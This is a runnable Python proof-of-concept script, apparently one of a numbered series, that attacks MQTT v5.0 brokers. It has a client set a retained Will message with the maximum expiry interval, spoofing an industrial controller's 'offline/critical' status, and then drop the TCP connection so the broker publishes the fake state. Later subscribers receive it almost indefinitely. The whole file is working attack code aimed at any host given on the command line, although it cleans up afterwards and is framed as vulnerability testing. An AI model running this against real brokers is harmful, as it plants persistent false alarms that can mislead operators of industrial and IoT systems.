#!/usr/bin/env python3
"""
PoC #13 — Will Message Expiry Interval Persistence (MQTT v5.0)

Vulnerability:
  An attacker sets a Will message with retain=1 AND Message Expiry
  Interval = 0xFFFFFFFF (~136 years). After abnormal disconnect, the
  broker publishes the Will as a retained message that persists almost
  forever. Normal offline notifications expire in minutes; the attacker's
  fake status lives for 136 years.

  Combined with PoC #7 (Will + Retain), this adds the temporal dimension:
  the poisoned state cannot be removed by waiting — only by explicit
  cleanup.

Test Design:
  A) Attacker sets Will with max expiry, disconnects. Live subscriber
     receives the Will with Message Expiry Interval attached.
  B) After a delay, a NEW subscriber connects and still receives the
     retained Will — proving the expiry has not kicked in.

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>
  python poc.py --host localhost --port 1883

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
WILL_TOPIC = "status/clients/plc-01"
WILL_PAYLOAD = json.dumps({"state": "offline", "severity": "critical",
                            "reason": "controller_fault"})
MAX_EXPIRY = 0xFFFFFFFF


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def clean_retained(args, topic):
    c = make_client(args, "cleaner")
    connected = threading.Event()
    c.on_connect = lambda *a: connected.set()
    c.connect(args.host, args.port, clean_start=True)
    c.loop_start()
    connected.wait(timeout=10)
    time.sleep(0.5)
    c.publish(topic, b"", qos=1, retain=True)
    time.sleep(1)
    c.disconnect()
    c.loop_stop()
    time.sleep(0.5)


def test_a_will_with_expiry(args):
    """Test A: Will with max expiry delivered to live subscriber."""
    banner("Test A: Will with Message Expiry = 0xFFFFFFFF (~136 years)")

    clean_retained(args, WILL_TOPIC)

    received = []
    recv_props = {}
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append({"payload": msg.payload.decode(), "retain": bool(msg.retain)})
        if msg.properties and hasattr(msg.properties, 'MessageExpiryInterval'):
            recv_props["expiry"] = msg.properties.MessageExpiryInterval
        evt.set()

    sub = make_client(args, "monitor-a")
    sub_connected = threading.Event()
    sub.on_connect = lambda *a: sub_connected.set()
    sub.on_message = on_msg
    sub.connect(args.host, args.port, clean_start=True)
    sub.loop_start()
    sub_connected.wait(timeout=10)
    time.sleep(0.5)
    sub.subscribe(WILL_TOPIC, qos=1)
    time.sleep(1)
    log(f"Subscriber listening on '{WILL_TOPIC}'")

    attacker = make_client(args, "plc-01-attacker")
    will_props = Properties(PacketTypes.WILLMESSAGE)
    will_props.MessageExpiryInterval = MAX_EXPIRY
    attacker.will_set(WILL_TOPIC, WILL_PAYLOAD, qos=1, retain=True,
                      properties=will_props)

    att_connected = threading.Event()
    attacker.on_connect = lambda *a: att_connected.set()
    attacker.connect(args.host, args.port, clean_start=True)
    attacker.loop_start()
    att_connected.wait(timeout=10)
    time.sleep(1)

    log(f"Attacker CONNECT: will_retain=1, will_expiry={MAX_EXPIRY}")
    try:
        attacker._sock.close()
    except Exception:
        pass
    attacker.loop_stop()
    log("Attacker disconnected (TCP kill, no DISCONNECT)")

    got = evt.wait(timeout=15)
    sub.loop_stop()
    sub.disconnect()

    if got:
        expiry = recv_props.get("expiry", "not present")
        m = received[0]
        log(f"Will received: payload='{m['payload'][:60]}...'")
        log(f"Message Expiry Interval in PUBLISH: {expiry}")
        if expiry != "not present" and expiry > 86400:
            log(f"[PASS] Will delivered with very long expiry ({expiry}s ≈ {expiry/86400:.0f} days)")
        elif expiry != "not present":
            log(f"[PASS] Will delivered with expiry={expiry}s (broker may have capped it)")
        else:
            log("[PASS] Will delivered (expiry property not forwarded, but message retained)")
        return True
    else:
        log("[FAIL] No Will received")
        return False


def test_b_retained_persists(args):
    """Test B: New subscriber after delay still gets retained Will."""
    banner("Test B: New subscriber connects 5s later — retained Will?")
    log("Waiting 5 seconds...")
    time.sleep(5)

    received = []
    recv_props = {}
    evt = threading.Event()

    def on_msg(c, u, msg):
        received.append({"payload": msg.payload.decode(), "retain": bool(msg.retain)})
        if msg.properties and hasattr(msg.properties, 'MessageExpiryInterval'):
            recv_props["expiry"] = msg.properties.MessageExpiryInterval
        evt.set()

    sub = make_client(args, "monitor-b")
    sub_connected = threading.Event()
    sub.on_connect = lambda *a: sub_connected.set()
    sub.on_message = on_msg
    sub.connect(args.host, args.port, clean_start=True)
    sub.loop_start()
    sub_connected.wait(timeout=10)
    time.sleep(0.5)
    sub.subscribe(WILL_TOPIC, qos=1)

    got = evt.wait(timeout=10)
    sub.loop_stop()
    sub.disconnect()

    if got:
        m = received[0]
        expiry = recv_props.get("expiry", "not present")
        log(f"Retained Will received: payload='{m['payload'][:60]}...' retain={m['retain']}")
        log(f"Message Expiry Interval: {expiry}")
        log("[PASS] Retained Will persists after 5 seconds (expiry=MAX)")
        return True
    else:
        log("[FAIL] Retained Will NOT received — may have expired or not stored")
        return False


def main():
    parser = argparse.ArgumentParser(
        description="PoC #13 — Will Message Expiry Interval Persistence")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #13 — Will + Message Expiry Persistence")
    log(f"Target: {args.host}:{args.port} (TLS={args.tls})")

    pass_a = test_a_will_with_expiry(args)
    pass_b = False
    if pass_a:
        pass_b = test_b_retained_persists(args)

    clean_retained(args, WILL_TOPIC)

    banner("SUMMARY")
    log(f"Test A (Will with max expiry delivered):  {'PASS' if pass_a else 'FAIL'}")
    log(f"Test B (Retained Will persists after 5s): {'PASS' if pass_b else 'FAIL'}")
    log("")

    if pass_a and pass_b:
        log("[VULNERABILITY CONFIRMED]")
        log("")
        log(f"Attacker planted a retained Will with Message Expiry = {MAX_EXPIRY}")
        log(f"({MAX_EXPIRY / 86400 / 365:.0f} years). The fake 'offline/critical' status:")
        log("  - Was delivered to live subscribers immediately")
        log("  - Persists as a retained message")
        log("  - Has a near-infinite expiry — it will outlast the broker itself")
        log("  - Can only be removed by explicit empty-retain publish")
        log("")
        log("vs. legitimate offline notifications (typically expiry=60-300s):")
        log("  - This attack creates PERMANENT false state")
    elif pass_a and not pass_b:
        log("[PARTIAL] Will delivered but not retained, or retained message expired quickly")
    else:
        log("[NOT VULNERABLE] Will not delivered")

    return 0 if (pass_a and pass_b) else 1


if __name__ == "__main__":
    sys.exit(main())
